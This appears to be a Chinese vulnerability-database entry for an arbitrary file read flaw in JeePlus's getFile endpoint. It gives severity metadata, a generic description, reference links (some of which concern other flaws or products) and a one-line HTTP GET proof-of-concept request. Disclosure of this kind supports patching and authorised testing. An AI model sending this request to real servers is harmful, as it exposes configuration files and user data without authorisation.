---
title: JeePlus低代码开发平台 getFile 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: jeeplus
product: JeePlus
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/9bb27a32-34e6-4516-b978-9f2345a110e6
biupoc_url: https://poc.biu.life/ti/GvY2Hi9y0cJfFzSz4NVh5kCHSX04AUb5r6pEnbkY8NllR1I1TyA71Ya8L_WvPwdmNOFvmgAOBxPUkRlKgyFyrX_V6SPIKXsFo5F94uQXlYwAc-mwF2hVEg
references:
- https://github.com/Nriver/wy876-POC
- https://www.cnblogs.com/pt007/p/11956111.html
- https://github.com/adysec/POC/blob/main/wpoc/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# JeePlus低代码开发平台 getFile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GvY2Hi9y0cJfFzSz4NVh5kCHSX04AUb5r6pEnbkY8NllR1I1TyA71Ya8L_WvPwdmNOFvmgAOBxPUkRlKgyFyrX_V6SPIKXsFo5F94uQXlYwAc-mwF2hVEg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：JeePlus
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
GET /jeeplus-vue/weboffice/getFile?_w_fname=x HTTP/1.1
```

独立文件：[`pocs/2024/2024_jeeplus低代码开发平台-getfile-任意文件读取漏洞.http`](../../pocs/2024/2024_jeeplus低代码开发平台-getfile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/9bb27a32-34e6-4516-b978-9f2345a110e6
- https://github.com/Nriver/wy876-POC
- https://www.cnblogs.com/pt007/p/11956111.html
- https://github.com/adysec/POC/blob/main/wpoc/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
